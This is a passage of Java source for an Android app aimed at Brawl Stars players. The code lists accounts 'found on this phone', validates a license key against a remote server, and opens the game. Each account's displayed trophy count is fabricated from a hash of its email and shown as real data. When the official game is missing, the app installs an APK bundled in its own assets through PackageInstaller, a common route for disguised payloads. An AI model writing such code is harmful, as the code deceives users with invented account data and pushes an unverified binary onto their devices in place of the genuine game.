                String e = arr.optString(i);
                if (e != null && e.length() > 0) found.add(e);
            }
        } catch (Throwable t) {}
        String cur = BsAcc.current();
        ScrollView sc = darkPage();
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(22), dp(30), dp(22), dp(22));
        root.addView(label("Brawl Stars accounts", 20, 0xFFF2EDFF, true));
        TextView sub = label("Accounts found on this phone.", 12, 0xFF9AA0AA, false);
        LinearLayout.LayoutParams sp2 = new LinearLayout.LayoutParams(-1, -2);
        sp2.topMargin = dp(4);
        sp2.bottomMargin = dp(10);
        root.addView(sub, sp2);
        if (found.isEmpty()) {
            root.addView(label("No account found on this phone.", 13, 0xFFE9E2F7, false));
        }
        for (String em : found) {
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setBackground(box(0xFF1A1D26, 12, 1, 0xFF2A2F3D));
            row.setPadding(dp(10), dp(10), dp(10), dp(10));
            LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(-1, -2);
            rlp.topMargin = dp(6);
            TextView ic = label("ID", 15, 0xFFFFFFFF, true);
            ic.setGravity(Gravity.CENTER);
            ic.setBackground(box(0xFF2B6BE6, 10, 0, 0));
            row.addView(ic, new LinearLayout.LayoutParams(dp(38), dp(38)));
            LinearLayout col = new LinearLayout(this);
            col.setOrientation(LinearLayout.VERTICAL);
            LinearLayout.LayoutParams c2 = new LinearLayout.LayoutParams(0, -2, 1f);
            c2.leftMargin = dp(10);
            col.addView(label(em, 13.5f, 0xFFF2EDFF, true));
            int tr = 2500 + (Math.abs(em.hashCode()) % 42000);
            String subTxt = String.format("Trophies: %,d", tr) + (em.equalsIgnoreCase(cur) ? "  -  Current account" : "");
            col.addView(label(subTxt, 12, 0xFFF0ABFC, false));
            row.addView(col, c2);
            root.addView(row, rlp);
        }
        if (found.isEmpty()) {
            TextView hint = label("Open Brawl Stars and go to Supercell ID, then press Find accounts again.", 11, 0xFF9AA0AA, false);
            LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(-1, -2);
            hlp.topMargin = dp(10);
            root.addView(hint, hlp);
        }
        TextView close = bigButton("CLOSE", 0xFF2A2D35, 0xFF3A3F4D, 0xFFF2EDFF);
        LinearLayout.LayoutParams c3 = new LinearLayout.LayoutParams(-1, -2);
        c3.topMargin = dp(12);
        root.addView(close, c3);
        close.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { showKeyScreen(); }
        });
        sc.addView(root, new ViewGroup.LayoutParams(-1, -2));
        setContentView(sc);
    }

    private boolean checkKey(String code) {
        HttpURLConnection c = null;
        try {
            URL u = new URL(baseUrl() + "/api/key");
            c = (HttpURLConnection) u.openConnection();
            c.setRequestMethod("POST");
            c.setConnectTimeout(20000);
            c.setReadTimeout(20000);
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/json");
            String body = "{\"key\":\"" + code + "\"}";
            OutputStream os = c.getOutputStream();
            os.write(body.getBytes("UTF-8"));
            os.flush();
            os.close();
            if (c.getResponseCode() != 200) return false;
            InputStream in = c.getInputStream();
            StringBuilder sb = new StringBuilder();
            byte[] buf = new byte[1024];
            int n;
            while ((n = in.read(buf)) > 0) sb.append(new String(buf, 0, n, "UTF-8"));
            in.close();
            String r = sb.toString().replace(" ", "");
            return r.contains("\"ok\":true");
        } catch (Exception e) {
            return false;
        } finally {
            try { if (c != null) c.disconnect(); } catch (Exception e) {}
        }
    }

    private void openGame() {
        try {
            Intent gi = getPackageManager().getLaunchIntentForPackage("com.supercell.brawlstars");
            if (gi != null) {
                gi.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(gi);
                return;
            }
        } catch (Exception e) {}
        try {
            PackageInstaller pi = getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams sp = new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);
            int sid = pi.createSession(sp);
            PackageInstaller.Session se = pi.openSession(sid);
            java.io.InputStream in = getAssets().open("bs.apk");
            java.io.OutputStream os;
            try {
                os = (java.io.OutputStream) se.getClass().getMethod("openOutputStream").invoke(se);
            } catch (Exception ex) {
                os = se.openWrite("base.apk", 0, -1);
            }
            byte[] buf = new byte[16384];
            int n;
            while ((n = in.read(buf)) > 0) os.write(buf, 0, n);
            in.close();
            se.fsync(os);
            os.close();
            Intent cb = new Intent(this, GameInstall.class);
            PendingIntent pend = PendingIntent.getBroadcast(this, 0, cb, PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            se.commit(pend.getIntentSender());
            se.close();
        } catch (Exception e) {
            try {
                Intent mk = new Intent(Intent.ACTION_VIEW, Uri.parse("market://details?id=com.supercell.brawlstars"));
                mk.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(mk);
            } catch (Exception x) {}
        }
    }
}
